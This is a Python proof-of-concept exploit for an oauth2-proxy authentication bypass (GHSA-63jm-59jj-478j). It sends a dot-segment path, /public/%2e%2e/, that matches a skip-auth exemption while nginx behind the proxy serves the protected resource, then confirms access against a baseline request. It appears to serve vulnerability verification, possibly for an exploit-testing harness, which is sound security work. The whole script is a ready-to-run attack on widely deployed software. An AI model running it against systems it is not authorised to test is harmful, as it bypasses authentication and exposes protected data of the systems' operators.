#!/usr/bin/env python3
"""Proof of concept for GHSA-63jm-59jj-478j (oauth2-proxy skip-auth path bypass).

oauth2-proxy (<= v7.15.4) matches --skip-auth-regex / --skip-auth-route
exemptions against a decoded request path.  When the request is proxied with
`proxyRawPath: true` the raw target is forwarded unchanged, and a downstream
server that resolves dot segments (nginx, for example) serves the protected
resource.

    GET /public/%2e%2e/   ->  exemption ^/public matches, nginx resolves to /

The script sends a baseline request to the protected path (which must require
authentication) and then the same resource through the crafted public-prefixed
path.  A 200 response carrying the protected content proves the bypass.

Usage: python3 -I poc.py <host> <port>

Exit codes: 0 = vulnerable (prints "ONEDAY-PROOF: ..."), 1 = not vulnerable,
2 = could not complete the check.
"""

import os
import socket
import sys

TIMEOUT = float(os.environ.get("POC_TIMEOUT", "15"))

# Deployment specific knobs.  Defaults describe the reference lab: oauth2-proxy
# with --skip-auth-regex=^/public, proxyRawPath: true, in front of nginx.
PUBLIC_PREFIX = os.environ.get("POC_PUBLIC_PREFIX", "public")
PROTECTED_PATH = os.environ.get("POC_PROTECTED_PATH", "/")
MARKER = os.environ.get("POC_MARKER", "Welcome to nginx!")

SIGN_IN_TITLE = "<title>Sign In</title>"


class CheckError(Exception):
    """Raised when the target could not be checked (not a 'not vulnerable')."""


def _decode_chunked(body: bytes) -> bytes:
    out = bytearray()
    while body:
        line, sep, rest = body.partition(b"\r\n")
        if not sep:
            break
        size_text = line.split(b";", 1)[0].strip()
        try:
            size = int(size_text, 16)
        except ValueError as exc:
            raise CheckError("malformed chunked response") from exc
        if size == 0:
            break
        out += rest[:size]
        body = rest[size + 2 :]
    return bytes(out)


def http_get(host: str, port: int, target: str):
    """Send one raw GET request and return (status, headers, body)."""
    request = (
        f"GET {target} HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        "User-Agent: oneday-poc/1.0\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("latin-1")

    try:
        with socket.create_connection((host, port), timeout=TIMEOUT) as sock:
            sock.settimeout(TIMEOUT)
            sock.sendall(request)
            raw = bytearray()
            while True:
                chunk = sock.recv(65536)
                if not chunk:
                    break
                raw += chunk
    except OSError as exc:
        raise CheckError(f"request to {target} failed: {exc}") from exc

    head, sep, body = bytes(raw).partition(b"\r\n\r\n")
    if not sep:
        raise CheckError(f"no complete HTTP response for {target}")

    lines = head.decode("latin-1").split("\r\n")
    try:
        status = int(lines[0].split()[1])
    except (IndexError, ValueError) as exc:
        raise CheckError(f"unexpected status line: {lines[0]!r}") from exc

    headers = {}
    for line in lines[1:]:
        name, _, value = line.partition(":")
        headers[name.strip().lower()] = value.strip()

    if headers.get("transfer-encoding", "").lower() == "chunked":
        body = _decode_chunked(body)

    return status, headers, body.decode("utf-8", "replace")


def main(argv):
    if len(argv) != 3:
        print(f"usage: {argv[0]} <host> <port>", file=sys.stderr)
        return 2

    host = argv[1]
    try:
        port = int(argv[2])
    except ValueError:
        print(f"invalid port: {argv[2]!r}", file=sys.stderr)
        return 2

    bypass_target = f"/{PUBLIC_PREFIX}/%2e%2e{PROTECTED_PATH}"

    try:
        base_status, _, base_body = http_get(host, port, PROTECTED_PATH)
        bypass_status, _, bypass_body = http_get(host, port, bypass_target)
    except CheckError as exc:
        print(f"check failed: {exc}", file=sys.stderr)
        return 2

    print(
        f"[*] baseline GET {PROTECTED_PATH} -> HTTP {base_status}, "
        f"bypass GET {bypass_target} -> HTTP {bypass_status}",
        file=sys.stderr,
    )

    if base_status == 200:
        print(
            f"baseline {PROTECTED_PATH} is already reachable without "
            "authentication; nothing to bypass here",
            file=sys.stderr,
        )
        return 1

    if bypass_status != 200:
        print(
            f"crafted path returned HTTP {bypass_status}; the skip-auth "
            "exemption did not reach the protected resource",
            file=sys.stderr,
        )
        return 1

    if SIGN_IN_TITLE in bypass_body:
        print("crafted path returned the oauth2-proxy sign-in page", file=sys.stderr)
        return 1

    if MARKER not in bypass_body:
        print(
            f"crafted path returned HTTP 200 but not the protected content "
            f"(marker {MARKER!r} missing); set POC_MARKER to a string from the "
            "protected page",
            file=sys.stderr,
        )
        return 1

    print(
        "ONEDAY-PROOF: unauthenticated GET "
        f"{bypass_target} returned HTTP 200 with protected content "
        f"(marker {MARKER!r}) while GET {PROTECTED_PATH} required "
        f"authentication (HTTP {base_status})"
    )
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
